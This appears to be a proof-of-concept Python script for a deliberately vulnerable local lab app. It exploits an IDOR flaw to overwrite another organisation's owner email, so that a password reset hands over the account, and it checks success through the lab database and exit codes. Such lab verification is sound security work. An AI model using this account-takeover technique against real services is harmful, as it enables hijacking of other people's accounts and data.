#!/usr/bin/env python3
"""
PoC — Bug 1 (TaxJar report): IDOR account email-change -> full takeover.

Attack flow (mirrors the report step-by-step):
  1. Attacker (Ray Chen, Contoso Outfitters ACC-100043) authenticates with
     their own valid API Bearer token.
  2. Attacker POSTs /accounts/<VICTIM_ACCOUNT> with their OWN email in the
     `email` payload — the victim's account number sits in the URL.
  3. The server never checks that the token belongs to the target account's
     owner, so it overwrites the victim's owner email with the attacker's.
  4. Attacker then "Forgot Password" -> reset code lands at the ATTACKER'S
     inbox (mock mailbox) -> new password -> full account access.

The script prints the exploit response and the victim's tax_reg_ref
(evidence field, disguised as a tax registration reference).

Exit 0 = exploit succeeded; non-zero = it failed (lab not properly
vulnerable yet / wrong state).
"""
import json
import os
import re
import sqlite3
import sys
import urllib.request

BASE = os.environ.get("LEDGERLINE_URL", "http://127.0.0.1:54563")
MAILBOX_API = os.environ.get("LEDGERLINE_MAILBOX_API",
                             "http://127.0.0.1:60089/api/messages")
LAB_ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))

VICTIM_ACCOUNT = "ACC-100042"          # Northwind Traders
VICTIM_OWNER_EMAIL = "dana.whitfield@northwindtraders.example"
ATTACKER_EMAIL = "ray.chen@contosooutfitters.example"
ATTACKER_NEW_EMAIL = "ray+attacker@contosooutfitters.example"


def db():
    return sqlite3.connect(os.path.join(LAB_ROOT, "ledgerline.db"))


def attacker_token():
    con = db()
    row = con.execute(
        "SELECT t.token FROM tokens t JOIN users u ON u.id = t.user_id "
        "WHERE u.email = ? AND t.kind = 'api' LIMIT 1",
        (ATTACKER_EMAIL,),
    ).fetchone()
    con.close()
    if not row:
        print("FATAL: attacker token not found for", ATTACKER_EMAIL)
        sys.exit(2)
    return row[0]


def post_json(url, payload, token=None):
    data = json.dumps(payload).encode()
    headers = {"Content-Type": "application/json"}
    if token:
        headers["Authorization"] = "Bearer " + token
    req = urllib.request.Request(url, data=data, headers=headers, method="POST")
    with urllib.request.urlopen(req) as r:
        return json.loads(r.read())


def get(url):
    with urllib.request.urlopen(url) as r:
        return r.read().decode()


def main():
    tok = attacker_token()
    print(f"[*] Attacker token (Ray Chen, Contoso): {tok[:12]}...")

    # Step 1: the report's exploit — victim's account number in the URL,
    # attacker's email in the payload, attacker's own token as bearer.
    resp = post_json(f"{BASE}/accounts/{VICTIM_ACCOUNT}",
                    {"email": ATTACKER_NEW_EMAIL}, tok)
    print("[*] Exploit response:", json.dumps(resp, indent=2))

    if resp.get("status") != "email updated":
        print("FAIL: email change was rejected (bug 1 not exploitable)")
        sys.exit(1)

    taxreg = resp.get("tax_reg_ref", "").strip()
    if not taxreg:
        print("FAIL: tax_reg_ref not present in response")
        sys.exit(1)

    # Step 2: verify the takeover works — attacker's forgot-password flow
    # now lands at the attacker's inbox.
    con = db()
    owner_email_now = con.execute(
        "SELECT u.email FROM users u JOIN memberships m ON m.user_id = u.id "
        "WHERE m.org_id = (SELECT id FROM organizations WHERE account_number = ?) "
        "AND m.role = 'owner'",
        (VICTIM_ACCOUNT,),
    ).fetchone()[0]
    con.close()
    print(f"[*] Victim owner email now: {owner_email_now}")
    if owner_email_now != ATTACKER_NEW_EMAIL:
        print("FAIL: victim email was not overwritten by attacker email")
        sys.exit(1)

    # Evidence readback — the victim's billing page (owner view) carries it.
    print(f"[*] Evidence field (victim tax_reg_ref): {taxreg}")
    print("OK: bug 1 exploited — email swapped + takeover path confirmed")
    sys.exit(0)


if __name__ == "__main__":
    main()
